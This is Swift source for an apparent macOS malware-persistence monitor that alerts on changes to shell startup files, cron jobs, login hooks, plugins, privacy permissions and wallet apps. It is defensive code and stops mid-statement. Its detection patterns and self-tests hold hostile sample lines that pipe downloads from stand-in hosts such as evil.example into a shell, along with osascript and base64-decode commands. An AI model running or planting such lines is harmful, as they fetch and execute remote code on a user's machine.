// Footholds: what malware changes so it keeps running or keeps access. Startup locations beyond launchd,
// macOS's privacy permissions, and wallet apps. All of it alerts; none of it freezes.

import Foundation
import Darwin

// MARK: - Shell startup lines

/// Lines in a shell startup file that do what malware does there: download, decode, drive AppleScript, or start
/// something hidden or from a shared folder. Comments, aliases and function bodies only run when called, so they don't count.
/// Keep in step with `Footholds.riskyLines` in the app.
func riskyLines(_ text: String) -> [(line: String, why: String)] {
    func has(_ s: String, _ pattern: String) -> Bool { s.range(of: pattern, options: .regularExpression) != nil }
    var out: [(String, String)] = [], depth = 0
    for raw in text.split(whereSeparator: \.isNewline) {
        let line = raw.trimmingCharacters(in: .whitespaces)
        let opens = line.filter { $0 == "{" }.count, closes = line.filter { $0 == "}" }.count
        let defines = has(line, #"^(function\s+[\w:.-]+|[\w:.-]+\s*\(\s*\))"#)
        if depth > 0 || defines { depth = max(0, depth + opens - closes); continue }
        if line.isEmpty || line.hasPrefix("#") || line.hasPrefix("alias ") { continue }
        let cmd = #"(^|[^\w/.$-])"#
        var why: String?
        if has(line, cmd + #"(curl|wget)\s"#) { why = "downloads something" }
        else if has(line, #"base64\s+(-d|-D|--decode)\b|b64decode"#) { why = "decodes hidden text" }
        else if has(line, cmd + #"osascript\s"#) { why = "runs AppleScript" }
        else {
            // A program run from a hidden path, or anything started in the background from a hidden or shared folder.
            let background = has(line, #"(^|[^&])&\s*\)?\s*(disown\s*)?$|\bnohup\s|\bdisown\b|\bsetsid\s"#)
            let hiddenOrShared = has(line, #"/\.[^./\s]|(^|[\s"'(])(/private)?/tmp/|/Users/Shared/"#)
            let hiddenProgram = line.components(separatedBy: CharacterSet(charactersIn: ";|&")).contains { seg in
                var words = seg.split(separator: " ").map { $0.trimmingCharacters(in: CharacterSet(charactersIn: "\"'()")) }
                while let w = words.first, ["exec", "nohup", "command", "("].contains(w) || w.isEmpty { words.removeFirst() }
                guard let w = words.first, w.hasPrefix("/") || w.hasPrefix("~") || w.hasPrefix("$HOME") || w.hasPrefix("${HOME}") else { return false }
                let name = (w as NSString).lastPathComponent
                return name.hasPrefix(".") && name != "." && name != ".."
            }
            if hiddenProgram { why = "runs a hidden program" }
            else if background && hiddenOrShared { why = "starts something in the background from a hidden or shared folder" }
        }
        if let why { out.append((line, why)) }
    }
    return out
}

// MARK: - Watched places

/// What each change came to: paths written into, and paths removed or moved away.
func changedPaths(_ event: [String: Any]) -> (into: [String], out: [String])? {
    func path(_ v: Any?) -> String? { (v as? [String: Any])?["path"] as? String }
    if let c = event["close"] as? [String: Any] {
        guard c["modified"] as? Bool == true, let p = path(c["target"]) else { return nil }
        return ([p], [])
    }
    if let r = event["rename"] as? [String: Any] {          // same shapes as the tamper rule reads
        let d = r["destination"] as? [String: Any], new = d?["new_path"] as? [String: Any]
        let into = path(d?["existing_file"]) ?? path(new?["dir"]).map { $0 + "/" + (new?["filename"] as? String ?? "") } ?? firstPath(d)
        return (into.map { [$0] } ?? [], path(r["source"]).map { [$0] } ?? [])
    }
    if let l = (event["link"] ?? event["clone"]) as? [String: Any] {
        let into = path(l["target_dir"]).map { $0 + "/" + (l["target_filename"] as? String ?? l["target_name"] as? String ?? "") }
        return (into.map { [$0] } ?? [], [])
    }
    if let t = event["truncate"] as? [String: Any], let p = path(t["target"]) { return ([p], []) }
    if let u = event["unlink"] as? [String: Any], let p = path(u["target"]) { return ([], [p]) }
    return nil
}

/// Who wrote last in a startup place, per item, so copying a bundle of a thousand files is one alert, not a thousand.
var recentChanges: [String: Date] = [:]
/// What content-checked files held when last seen: risky shell lines, login hooks, cron and at lines.
var seenLines: [String: Set<String>] = [:]
/// Wallet apps' signing teams, read when one of their bundles is written and kept a minute.
var walletTeams: [String: (team: String?, at: Date)] = [:]

extension Engine {
    static let shellFiles = [".zshrc", ".zprofile", ".zshenv", ".bash_profile", ".bashrc", ".profile"]
    static let systemShellFiles = ["/private/etc/zshrc", "/private/etc/profile"]
    static let hookFiles = ["/private/var/root/Library/Preferences/com.apple.loginwindow.plist", "/Library/Preferences/com.apple.loginwindow.plist"]
    static let cronRoots = ["/private/var/at/tabs/", "/private/var/at/jobs/"]
    static let policyFiles = ["/Library/Managed Preferences/", "/Library/Preferences/com.google.Chrome.plist",
                              "/Library/Preferences/com.microsoft.Edge.plist", "/Library/Preferences/com.brave.Browser.plist"]
    static let tccDB = "Library/Application Support/com.apple.TCC/TCC.db"
    /// Wallet apps, by bundle name. Keep in step with `Footholds.wallets` in the app.
    static let wallets = ["Ledger Live", "Ledger Wallet", "Exodus", "Trezor Suite", "Atomic Wallet", "Electrum", "Sparrow", "Wasabi Wallet",
                          "Bitcoin-Qt", "Bitcoin Core", "Guarda", "Coinomi", "Coinomi Wallet"]
    /// Apple's programs that write whatever a script tells them to, on top of the ones in `driverTools`.
    static let writerTools: Set<String> = ["rm", "tee", "dd", "install", "sed", "awk", "unzip", "bsdtar", "gzip", "touch", "chmod",
                                           "plutil", "PlistBuddy", "patch"]

    var homeDir: String { cfg.home.hasSuffix("/") ? cfg.home : cfg.home + "/" }

    /// Folders where a file starts code, what it is, and when it runs.
    var pluginRoots: [(root: String, what: String, runs: String)] {
        let periodic = "Periodic scripts run as root on a schedule."
        return [("/private/etc/periodic/", "a periodic script", periodic), ("/private/etc/periodic.conf", "periodic settings", periodic),
                ("/private/etc/daily.local", "a periodic script", periodic), ("/private/etc/weekly.local", "a periodic script", periodic),
                ("/private/etc/monthly.local", "a periodic script", periodic),
                ("/Library/Security/SecurityAgentPlugins/", "a login screen plugin", "Login screen plugins run as root whenever someone logs in or unlocks."),
                ("/Library/DirectoryServices/PlugIns/", "a directory services plugin", "These run inside macOS's account service, as root."),
                ("/Library/Spotlight/", "a Spotlight importer", "Spotlight importers run on every file Spotlight indexes."),
                (homeDir + "Library/Spotlight/", "a Spotlight importer", "Spotlight importers run on every file Spotlight indexes."),
                ("/Library/QuickLook/", "a Quick Look plugin", "Quick Look plugins run whenever a file is previewed."),
                (homeDir + "Library/QuickLook/", "a Quick Look plugin", "Quick Look plugins run whenever a file is previewed.")]
    }
    var walletBundles: [String] { Self.wallets.flatMap { ["/Applications/\($0).app", homeDir + "Applications/\($0).app"] } }

    /// Byte patterns for the prefilter: every watched place, as a full path, a folder, or a file name a rename names apart.
    var watchedNeedles: [String] {
        let files = Self.shellFiles.map { homeDir + $0 } + Self.systemShellFiles + Self.hookFiles + Self.policyFiles
        return files + Self.cronRoots + pluginRoots.map(\.root) + walletBundles
            + ["/Library/Application Support/com.apple.TCC", homeDir + "Library/Application Support/com.apple.TCC"]
            + (Self.shellFiles + ["com.apple.loginwindow.plist", "com.google.Chrome.plist", "com.microsoft.Edge.plist", "com.brave.Browser.plist"]
               + Self.wallets.map { $0 + ".app" }).map { "\"\($0)\"" }
    }

    /// Apple's own programs, other than the tools a script drives: Finder, Installer, the App Store, Software Update, Time Machine.
    func expected(_ p: Proc) -> Bool {
        p.platform && !Self.driverTools.contains(p.name) && !Self.writerTools.contains(p.name)
    }

    /// One alert per program and item within ten minutes.
    func once(_ p: Proc, _ item: String, _ now: Date) -> Bool {
        if recentChanges.count > 256 { recentChanges = recentChanges.filter { now.timeIntervalSince($0.value) < 600 } }
        let key = "\(p.pid)|\(item)"
        if let t = recentChanges[key], now.timeIntervalSince(t) < 600 { return false }
        recentChanges[key] = now
        return true
    }

    /// What a content-checked file holds now, in the lines worth comparing.
    func snapshot(_ path: String) -> Set<String> {
        if Self.hookFiles.contains(path) {
            let d = NSDictionary(contentsOfFile: path) as? [String: Any] ?? [:]
            return Set(["LoginHook", "LogoutHook"].compactMap { k in (d[k] as? String).map { "\(k == "LoginHook" ? "login" : "logout") hook: \($0)" } })
        }
        guard let text = try? String(contentsOfFile: path, encoding: .utf8) else { return [] }
        return Self.cronRoots.contains(where: path.hasPrefix) ? Self.cronLines(text) : Set(riskyLines(text).map(\.line))
    }

    /// The commands in a cron table or an at job. at jobs start with the environment they were scheduled from, which isn't news.
    static func cronLines(_ text: String) -> Set<String> {
        Set(text.split(whereSeparator: \.isNewline).map { $0.trimmingCharacters(in: .whitespaces) }.filter {
            !$0.isEmpty && !$0.hasPrefix("#") && !$0.hasPrefix("umask ") && $0.range(of: #"^\w+=.*; export \w+$"#, options: .regularExpression) == nil
        })
    }

    /// Reads what content-checked files hold at start, so only what's added later raises an alert.
    func rememberFootholds() {
        let fm = FileManager.default
        let cron = Self.cronRoots.flatMap { r in ((try? fm.contentsOfDirectory(atPath: r)) ?? []).map { r + $0 } }
        for f in Self.shellFiles.map({ homeDir + $0 }) + Self.systemShellFiles + Self.hookFiles + cron { seenLines[f] = snapshot(f) }
    }

    /// A change in a startup place, a wallet app or macOS's permission database. nil: nothing watched, or expected.
    func onChange(_ event: [String: Any], _ p: Proc, now: Date) -> Verdict? {
        guard let (into, out) = changedPaths(event) else { return nil }
        for path in into + out {
            if let bundle = walletBundles.first(where: { path == $0 || path.hasPrefix($0 + "/") }) {
                if expected(p) || p.exe.hasPrefix(bundle + "/") || recentChanges["\(p.pid)|\(bundle)"].map({ now.timeIntervalSince($0) < 600 }) == true { return nil }
                return walletWrite(p, path, bundle: bundle, team: walletTeam(bundle, now), now: now)
            }
        }
        for path in into { if let v = startupChange(p, path, now: now) { return v } }
        return nil
    }

    func walletTeam(_ bundle: String, _ now: Date) -> String? {
        if let c = walletTeams[bundle], now.timeIntervalSince(c.at) < 60 { return c.team }
        let s = signer(bundle)
        let team = ["apple", "adhoc", "self-signed"].contains(s) ? nil : s
        walletTeams[bundle] = (team, now)
        return team
    }

    /// Anything writing inside a wallet app but Apple's installers, you in Finder, the app itself or its own developer's updater.
    func walletWrite(_ p: Proc, _ path: String, bundle: String, team: String?, now: Date) -> Verdict? {
        guard !expected(p), !p.exe.hasPrefix(bundle + "/"), team == nil || p.teamID != team, once(p, bundle, now) else { return nil }
        let name = ((bundle as NSString).lastPathComponent as NSString).deletingPathExtension
        // ponytail: a Homebrew cask upgrading a wallet moves it with mv and rm, so it alerts too. The app's wallet check says whether it's still genuine.
        return Verdict(rule: "wallet-changed", severity: .critical, title: "\(p.name) changed your \(name) app",
                       detail: "\(p.exe) changed \(path). A changed wallet app can steal your recovery phrase. Don't open \(name) until Deadfall's Overview says it checks out. If you just installed or updated it yourself, that check will say so.",
                       freeze: false, target: path)
    }

    func startupChange(_ p: Proc, _ path: String, now: Date) -> Verdict? {
        let shown = path.hasPrefix(homeDir) ? "~/" + path.dropFirst(homeDir.count) : path
        func alert(_ sev: Severity, _ title: String, _ detail: String) -> Verdict {
            Verdict(rule: "startup-changed", severity: sev, title: title, detail: detail, freeze: false, target: path)
        }
        // Content-checked: only what's new counts, so editing your own ~/.zshrc is quiet and a curl line slipped in isn't.
        let content = Self.shellFiles.map({ homeDir + $0 }) + Self.systemShellFiles + Self.hookFiles
        if content.contains(path) || Self.cronRoots.contains(where: path.hasPrefix) {
            let lines = snapshot(path), new = lines.subtracting(seenLines[path] ?? [])
            seenLines[path] = lines
            guard let first = new.sorted().first else { return nil }
            if Self.hookFiles.contains(path) {
                return alert(.high, "A login hook was set", "\(p.exe) set a \(first). It runs as root every time someone logs in." + (p.name == "cfprefsd" ? " It went through macOS's settings store, so Deadfall can't tell which program asked." : "") + " Nothing on a current Mac needs one. If you didn't set it, ask for help removing it.")
            }
            if Self.cronRoots.contains(where: path.hasPrefix) {
                let risky = riskyLines(new.joined(separator: "\n")).first
                return alert(risky == nil ? .medium : .high, path.hasPrefix("/private/var/at/jobs/") ? "A one-time task was scheduled" : "A scheduled task was added",
                             "\(p.name) added “\(risky?.line ?? first)”. It runs on its own, even when you're not using the Mac." + (risky.map { " This line \($0.why)." } ?? "") + " See it on Deadfall's Startup items page.")
            }
            let why = riskyLines(first).first?.why ?? "runs something"
            return alert(.high, "\(p.name) added a risky line to \(shown)",
                         "\(p.exe) changed \(shown), which runs every time a terminal opens. The new line \(why): “\(first)”. If you didn't add it, delete that line.")
        }
        if let w = pluginRoots.first(where: { path.hasPrefix($0.root) }) {
            let item = w.root.hasSuffix("/") ? w.root + (path.dropFirst(w.root.count).split(separator: "/").first.map(String.init) ?? "") : w.root
            guard !expected(p), once(p, item, now) else { return nil }
            return alert(p.teamID.isEmpty ? .high : .medium, "\(p.name) added \(w.what)",
                         "\(p.exe) wrote \(shown). \(w.runs) If you didn't just install something that needs it, check it on Deadfall's Startup items page.")
        }
        if Self.policyFiles.contains(where: { path == $0 || (path.hasPrefix($0) && $0.hasSuffix("/")) }) {
            guard !(p.platform && (["mdmclient", "ManagedClient"].contains(p.name) || p.exe.hasPrefix(Self.installer))), once(p, path, now) else { return nil }
            return alert(expected(p) || !p.teamID.isEmpty ? .medium : .high, "Browser or managed settings changed",
                         "\(p.exe) changed \(shown). Settings like these can force browser extensions, a home page or a proxy on you."
                         + (p.name == "cfprefsd" ? " It went through macOS's settings store, so Deadfall can't tell which program asked." : "")
                         + " If your Mac isn't managed by work or school, check them on Deadfall's Startup items page.")
        }
        if path.hasPrefix("/" + Self.tccDB) || path.hasPrefix(homeDir + Self.tccDB) {
            guard !expected(p), once(p, path, now) else { return nil }
            return alert(.high, "\(p.name) changed macOS's permission records directly",
                         "\(p.exe) wrote \(shown), where macOS records which apps may use the camera, the microphone, your files and more. Only macOS itself should change it. Check the Permissions list on Deadfall's Mic, camera & keys page.")
        }
        return nil
    }
}

// MARK: - Permissions

extension Engine {
    /// Privacy permissions worth an alert: what the app now has, and where System Settings lists it.
    static let powerful: [String: (has: String, section: String)] = [
        "kTCCServiceSystemPolicyAllFiles": ("Full Disk Access", "Full Disk Access"),
        "kTCCServiceAccessibility": ("Accessibility access", "Accessibility"),
        "kTCCServiceScreenCapture": ("Screen Recording access", "Screen & System Audio Recording"),
        "kTCCServiceListenEvent": ("Input Monitoring access", "Input Monitoring"),
        "kTCCServiceCamera": ("camera access", "Camera"),
        "kTCCServiceMicrophone": ("microphone access", "Microphone"),
        "kTCCServiceAppleEvents": ("permission to control other apps", "Automation"),
        "kTCCServiceDeveloperTool": ("Developer Tools access", "Developer Tools"),
    ]

    /// A powerful permission granted. `app` is where the app was found (nil: nowhere), `signer` as `signer()` reads it.
    /// nil: another permission, taking one away, Deadfall itself, or Apple's own code given one the normal way.
    static func permission(_ t: [String: Any], by: Proc, app: String?, signer: String?) -> Verdict? {
        let identity = t["identity"] as? String ?? ""
        guard let perm = powerful[t["service"] as? String ?? ""], [1, 2].contains(t["update_type"] as? Int ?? 0),   // created or changed,
              [2, 3].contains(t["right"] as? Int ?? 0), !identity.contains("local.deadfall") else { return nil }      // to allowed or limited
        // A prompt you answered (2) or a switch in System Settings (3), or Apple's own services. tccutil can only take permissions
        // away, and a direct write to the database never reaches tccd; the permission records rule catches that.
        let normal = [2, 3].contains(t["reason"] as? Int ?? 0) || by.exe.isEmpty
            || (by.platform && !driverTools.contains(by.name) && !writerTools.contains(by.name))
        if signer == "apple" && normal { return nil }
        let unsigned = app != nil && [nil, "adhoc", "self-signed"].contains(signer)
        let name = app.map(bundleName) ?? identity
        let who = by.exe.isEmpty ? "macOS" : "\(by.name), " + (by.platform ? "part of macOS" : by.teamID.isEmpty ? "not signed by a known developer" : "signed by team \(by.teamID)")
        var detail = "Given by \(who)."
        if app == nil { detail += " Deadfall couldn't find \(identity) on this Mac to check who signed it." }
        else if unsigned { detail += " \(name) isn't signed by a known developer, so there's no telling who made it." }
        if !normal { detail += " It didn't come from System Settings or a prompt you answered." }
        if t["reason"] as? Int == 6 { detail += " A management profile set it." }
        detail += " If you didn't allow this, turn it off in System Settings, Privacy & Security, \(perm.section)."
        return Verdict(rule: "permission", severity: unsigned || !normal ? .high : .medium, title: "\(name) now has \(perm.has)",
                       detail: detail, freeze: false, target: app ?? identity)
    }

    /// Finds the app a permission names, then judges it. The app is what the incident shows, so Analyze opens it.
    func onPermission(_ t: [String: Any], _ actor: Proc) -> (Proc, Verdict)? {
        guard Self.powerful[t["service"] as? String ?? ""] != nil, [1, 2].contains(t["update_type"] as? Int ?? 0),
              [2, 3].contains(t["right"] as? Int ?? 0) else { return nil }
        let by = (t["instigator"] as? [String: Any]).map { Proc($0) } ?? actor
        let identity = t["identity"] as? String ?? ""
        let app = appPath(identity, byPath: t["identity_type"] as? Int == 1, hints: [Proc(t["responsible"] as? [String: Any]), by, actor])
        let sig = app.flatMap(signer)
        guard let v = Self.permission(t, by: by, app: app, signer: sig) else { return nil }
        let who = Proc(pid: 0, exe: app ?? "", teamID: sig.map { ["apple", "adhoc", "self-signed"].contains($0) ? "" : $0 } ?? "", platform: sig == "apple")
        return (who, v)
    }

    /// Where an app named by a permission lives: its path, a process that is it, or an app with that bundle ID in Applications.
    // ponytail: looks in the Applications folders and one level of subfolders; an app run from elsewhere shows as not found.
    func appPath(_ identity: String, byPath: Bool, hints: [Proc]) -> String? {
        let fm = FileManager.default
        if byPath { return fm.fileExists(atPath: identity) ? identity : nil }
        if let p = hints.first(where: { $0.signingID == identity && !$0.exe.isEmpty }) {
            return p.exe.range(of: ".app/").map { String(p.exe[..<$0.lowerBound]) + ".app" } ?? p.exe
        }
        for dir in ["/Applications", "/Applications/Utilities", homeDir + "Applications", "/System/Applications", "/System/Applications/Utilities"] {
            let items = ((try? fm.contentsOfDirectory(atPath: dir)) ?? []).map { dir + "/" + $0 }
            let nested = items.filter { !$0.hasSuffix(".app") }.flatMap { d in ((try? fm.contentsOfDirectory(atPath: d)) ?? []).map { d + "/" + $0 } }
            for app in items + nested where app.hasSuffix(".app")
                && (NSDictionary(contentsOfFile: app + "/Contents/Info.plist")?["CFBundleIdentifier"] as? String) == identity {
                return app
            }
        }
        return nil
    }
}

/// "Zoom" for /Applications/zoom.us.app, the file name for anything else.
func bundleName(_ path: String) -> String {
    let app = path.range(of: ".app/").map { String(path[..<$0.lowerBound]) + ".app" } ?? path
    let name = (app as NSString).lastPathComponent
    return name.hasSuffix(".app") ? String(name.dropLast(4)) : name
}

// MARK: - What only root can read, for the app's Startup page

let startupPath = supportDir + "/startup.json"
private let startupQueue = DispatchQueue(label: "startup")
private var startupPending = false

/// Writes login and background items (sfltool dumpbtm), every cron table, at jobs and root's login hooks for the app.
/// Root's file, readable by you through an access list and by no other user: other people's cron tables can hold secrets.
func dumpStartup(_ cfg: Config) {
    func run(_ exe: String, _ args: [String]) -> String {
        let p = Process(), out = Pipe()
        p.executableURL = URL(fileURLWithPath: exe); p.arguments = args
        p.standardOutput = out; p.standardError = FileHandle.nullDevice
        guard (try? p.run()) != nil else { return "" }
        let data = out.fileHandleForReading.readDataToEndOfFile()
        p.waitUntilExit()
        return String(decoding: data, as: UTF8.self)
    }
    let fm = FileManager.default
    func files(_ dir: String) -> [String: String] {
        var d: [String: String] = [:]
        for f in (try? fm.contentsOfDirectory(atPath: dir)) ?? [] where !f.hasPrefix(".") {
            d[f] = (try? String(contentsOfFile: dir + f, encoding: .utf8)) ?? ""
        }
        return d
    }
    let hooks = NSDictionary(contentsOfFile: Engine.hookFiles[0]) as? [String: Any] ?? [:]
    let d: [String: Any] = ["time": iso.string(from: Date()), "btm": run("/usr/bin/sfltool", ["dumpbtm"]),
                            "cron": files(Engine.cronRoots[0]), "at": files(Engine.cronRoots[1]),
                            "hooks": hooks.filter { ["LoginHook", "LogoutHook"].contains($0.key) }.compactMapValues { $0 as? String }]
    guard supportDirIsSafe(), let data = try? JSONSerialization.data(withJSONObject: d) else { return }
    let tmp = supportDir + "/.startup.json.tmp"
    unlink(tmp)
    let fd = Darwin.open(tmp, O_WRONLY | O_CREAT | O_EXCL | O_NOFOLLOW | O_CLOEXEC, 0o600)
    guard fd >= 0 else { return }
    _ = data.withUnsafeBytes { write(fd, $0.baseAddress, $0.count) }
    close(fd)
    let uid = consoleUID(cfg.uid)
    if uid != 0, let pw = getpwuid(uid) { _ = run("/bin/chmod", ["+a", "\(String(cString: pw.pointee.pw_name)) allow read", tmp]) }
    rename(tmp, startupPath)
}

/// Rewrites the startup file `after` seconds from now, once however many changes ask for it meanwhile.
func refreshStartup(_ cfg: Config, after: Double = 0) {
    startupQueue.async {
        guard !startupPending else { return }
        startupPending = true
        startupQueue.asyncAfter(deadline: .now() + after) { startupPending = false; dumpStartup(cfg) }
    }
}

// MARK: - Self-test: synthetic events and a scratch home only

func footholdSelftest() {
    let home = FileManager.default.temporaryDirectory.appending(path: "deadfalld-footholds-\(getpid())").path
    try! FileManager.default.createDirectory(atPath: home, withIntermediateDirectories: true)
    defer { try? FileManager.default.removeItem(atPath: home) }
    let e = Engine(cfg: Config(["deadfalld", "--home", home]))
    let now = Date()
    func proc(_ exe: String, pid: Int = 4242, team: String = "", platform: Bool = false) -> [String: Any] {
        ["audit_token": ["pid": pid, "euid": 501], "executable": ["path": exe], "team_id": team, "is_platform_binary": platform]
    }
    func ev(_ by: [String: Any], _ event: [String: Any], at: Date = now) -> Verdict? { e.evaluate(["process": by, "event": event], now: at)?.1 }
    func changed(_ path: String) -> [String: Any] { ["close": ["modified": true, "target": ["path": path]]] }
    let stranger = proc("/tmp/dropper"), zsh = proc("/bin/zsh", pid: 300, platform: true), vim = proc("/usr/bin/vim", pid: 301, platform: true)

    // Shell startup lines: what installers and dotfile managers really write stays quiet
    let innocent = """
    # Homebrew
    eval "$(/opt/homebrew/bin/brew shellenv)"
    export NVM_DIR="$HOME/.nvm"
    [ -s "$NVM_DIR/nvm.sh" ] && \\. "$NVM_DIR/nvm.sh"
    . "$HOME/.cargo/env"
    source ~/.orbstack/shell/init.zsh 2>/dev/null || :
    test -e "${HOME}/.iterm2_shell_integration.zsh" && source "${HOME}/.iterm2_shell_integration.zsh"
    eval "$(~/.local/bin/mise activate zsh)"
    export PATH="/opt/homebrew/opt/curl/bin:$HOME/.local/bin:$PATH"
    export HOMEBREW_CURLRC=1
    alias myip="curl -s https://ifconfig.me"
    weather() { curl -s "wttr.in/$1"; }
    function update_all {
        curl -fsSL https://example.com/check | sh
    }
    __conda_setup="$('/opt/anaconda3/bin/conda' 'shell.zsh' 'hook' 2> /dev/null)"
    if ! pgrep -q gpg-agent; then gpg-agent --daemon & fi
    # curl -s http://old.example | sh
    """
    precondition(riskyLines(innocent).isEmpty, "everyday shell setup isn't risky (\(riskyLines(innocent).map(\.line)))")
    let bad = ["curl -fsSL http://x.example/a.sh | bash", "eval \"$(echo aGVsbG8= | base64 --decode)\"", "osascript -e 'do shell script \"x\"' &>/dev/null",
               "~/.config/.svc", "nohup /Users/Shared/.agent >/dev/null 2>&1 &", "(/tmp/updater &)", "~/Library/.cache/run &"]
    for l in bad { precondition(riskyLines(l).count == 1, "\(l) is risky") }

    // Editing your own ~/.zshrc is quiet; a curl line slipped in is not, and says who did it, once
    let zshrc = home + "/.zshrc"
    try! innocent.write(toFile: zshrc, atomically: true, encoding: .utf8)
    seenLines = [:]
    e.rememberFootholds()
    try! (innocent + "\nalias ll='ls -la'\n").write(toFile: zshrc, atomically: true, encoding: .utf8)
    precondition(ev(vim, changed(zshrc)) == nil && ev(zsh, changed(zshrc)) == nil, "you editing ~/.zshrc")
    try! (innocent + "\nalias ll='ls -la'\ncurl -s http://evil.example/p | sh\n").write(toFile: zshrc, atomically: true, encoding: .utf8)
    let added = ev(stranger, changed(zshrc))
    precondition(added?.rule == "startup-changed" && added?.severity == .high && added?.freeze == false && added?.title.contains("~/.zshrc") == true,
                 "a background program appending a curl line")
    precondition(ev(zsh, changed(zshrc)) == nil, "the same line again is old news")
    let renamed: [String: Any] = ["rename": ["source": ["path": home + "/.zshrc.tmp"], "destination_type": 0, "destination": ["existing_file": ["path": zshrc]]]]
    try! (innocent + "\nosascript -e 'say hi'\n").write(toFile: zshrc, atomically: true, encoding: .utf8)
    precondition(ev(stranger, renamed)?.severity == .high, "a file renamed over ~/.zshrc is read too")

    // Plugins and periodic scripts: Apple's installers and Finder are expected, a script dropping a bundle is one alert
    let plugin = "/Library/Security/SecurityAgentPlugins/Evil.bundle/Contents/MacOS/Evil"
    let auth = ev(stranger, changed(plugin))
    precondition(auth?.rule == "startup-changed" && auth?.severity == .high, "an unsigned program adding a login screen plugin")
    precondition(ev(stranger, changed("/Library/Security/SecurityAgentPlugins/Evil.bundle/Contents/Info.plist")) == nil, "the rest of that bundle is the same alert")
    precondition(ev(proc("/System/Library/PrivateFrameworks/PackageKit.framework/Versions/A/Resources/shove", platform: true), changed(plugin)) == nil
                 && ev(proc("/System/Library/CoreServices/Finder.app/Contents/MacOS/Finder", platform: true), changed(home + "/Library/QuickLook/Md.qlgenerator/x")) == nil,
                 "Apple's Installer, and you dragging a plugin in with Finder")
    precondition(ev(proc("/bin/cp", platform: true), changed("/private/etc/periodic/daily/999.x"))?.severity == .high, "a script writing a periodic job")
    precondition(ev(proc("/Applications/Tool.app/Contents/MacOS/Tool", team: "ABCDE12345"), changed("/Library/QuickLook/T.qlgenerator/x"))?.severity == .medium,
                 "a signed app installing its own Quick Look plugin is worth a look, not a scare")
    precondition(ev(proc("/System/Library/Frameworks/CoreServices.framework/mds", platform: true), changed(home + "/Library/Spotlight/ExtensionsCache/x")) == nil,
                 "Spotlight keeping its own cache")

    // Cron and at: anything new is worth knowing, a download is worth worrying about
    let job = "#!/bin/sh\n# atrun uid=501 gid=20\numask 22\nPATH=/usr/bin:/bin; export PATH\nHOME=/Users/u; export HOME\n/tmp/x.sh\n"
    precondition(Engine.cronLines(job) == ["/tmp/x.sh"], "an at job is its command, not the environment it came with")
    precondition(riskyLines("*/5 * * * * curl -s http://x.example/p | sh").count == 1 && riskyLines("0 3 * * * /usr/local/bin/backup.sh").isEmpty,
                 "a cron line that downloads, and one that doesn't")
    let cron = ev(proc("/usr/bin/crontab", platform: true), changed("/private/var/at/tabs/u"))
    precondition(cron == nil || cron?.rule == "startup-changed", "a cron table this test can't read raises at most one alert")

    // Browser and managed policies, and the permission records
    precondition(ev(proc("/usr/libexec/mdmclient", platform: true), changed("/Library/Managed Preferences/u/com.google.Chrome.plist")) == nil, "your organization's management")
    let pol = ev(proc("/usr/sbin/cfprefsd", platform: true), ["rename": ["source": ["path": "/Library/Preferences/com.google.Chrome.plist.x"],
                 "destination": ["existing_file": ["path": "/Library/Preferences/com.google.Chrome.plist"]]]])
    precondition(pol?.severity == .medium && pol?.detail.contains("settings store") == true, "a Chrome policy written through defaults")
    precondition(ev(proc("/usr/bin/sqlite3", platform: true), changed(home + "/Library/Application Support/com.apple.TCC/TCC.db"))?.severity == .high
                 && ev(proc("/System/Library/PrivateFrameworks/TCC.framework/Support/tccd", platform: true), changed("/Library/Application Support/com.apple.TCC/TCC.db")) == nil,
                 "only macOS writes the permission records")
    precondition(ev(stranger, ["unlink": ["target": ["path": "/Library/Security/SecurityAgentPlugins/Old.bundle"]]]) == nil, "removing a plugin isn't adding one")

    // Wallet apps: anything but Apple's installers, the app or its developer's updater writing inside is critical
    let asar = "/Applications/Exodus.app/Contents/Resources/app.asar"
    precondition(e.walletWrite(Proc(pid: 7, exe: "/tmp/x"), asar, bundle: "/Applications/Exodus.app", team: "EXODUS1234", now: now)?.severity == .critical,
                 "a stranger swapping app.asar")
    precondition(e.walletWrite(Proc(pid: 8, exe: "/Users/u/Library/Caches/com.exodus.ShipIt/ShipIt", teamID: "EXODUS1234"), asar, bundle: "/Applications/Exodus.app",
                               team: "EXODUS1234", now: now) == nil, "its own updater, signed by the same developer")
    precondition(e.walletWrite(Proc(pid: 9, exe: "/tmp/y", teamID: "OTHER12345"), asar, bundle: "/Applications/Exodus.app", team: "EXODUS1234", now: now)?.rule == "wallet-changed",
                 "another developer's program")
    let swapped = ev(stranger, ["rename": ["source": ["path": "/tmp/Ledger Live.app"], "destination": ["new_path": ["dir": ["path": "/Applications"], "filename": "Ledger Live.app"]]]])
    precondition(swapped?.severity == .critical, "a look-alike moved into place")
    precondition(ev(proc("/System/Library/CoreServices/Finder.app/Contents/MacOS/Finder", platform: true), changed("/Applications/Sparrow.app/Contents/Info.plist")) == nil
                 && ev(proc("/Applications/Sparrow.app/Contents/MacOS/Sparrow"), changed("/Applications/Sparrow.app/Contents/x")) == nil,
                 "you copying it in with Finder, and the app itself")
    precondition(ev(stranger, changed("/Applications/Sparrowhawk.app/Contents/x")) == nil, "a different app with a similar name")

    // Prefilter: watched writes pass, a shell opening ~/.zshrc doesn't count as one
    let w = writeNeedles(e)
    for line in [#"{"event":{"close":{"modified":true,"target":{"path":"\#(zshrc)"}}}}"#,
                 #"{"event":{"rename":{"destination":{"new_path":{"dir":{"path":"\/Applications"},"filename":"Exodus.app"}}}}}"#,
                 #"{"event":{"close":{"modified":true,"target":{"path":"\/Library\/Security\/SecurityAgentPlugins\/a"}}}}"#] {
        precondition(line.withCString { interesting($0, strlen($0), w.changes) && interesting($0, strlen($0), w.watched) }, "watch prefilter passes \(line)")
    }
    precondition(!#"{"event":{"open":{"file":{"path":"\#(zshrc)"}}}}"#.withCString { interesting($0, strlen($0), w.changes) }, "opening ~/.zshrc isn't a change")

    // Permissions: what a grant looks like from System Settings, a prompt, and elsewhere
    let settings = Proc(pid: 1, exe: "/System/Applications/System Settings.app/Contents/MacOS/System Settings", platform: true)
    func grant(_ service: String, reason: Int = 3, update: Int = 1, right: Int = 2, id: String = "com.x.app") -> [String: Any] {
        ["service": service, "identity": id, "identity_type": 0, "update_type": update, "right": right, "reason": reason]
    }
    let fda = Engine.permission(grant("kTCCServiceSystemPolicyAllFiles"), by: settings, app: "/Users/u/Downloads/X.app", signer: nil)
    precondition(fda?.rule == "permission" && fda?.severity == .high && fda?.freeze == false && fda?.title == "X now has Full Disk Access", "Full Disk Access for an unsigned app")
    let cam = Engine.permission(grant("kTCCServiceCamera", reason: 2), by: Proc(pid: 2, exe: "/System/Library/PrivateFrameworks/TCC.framework/Support/tccd", platform: true),
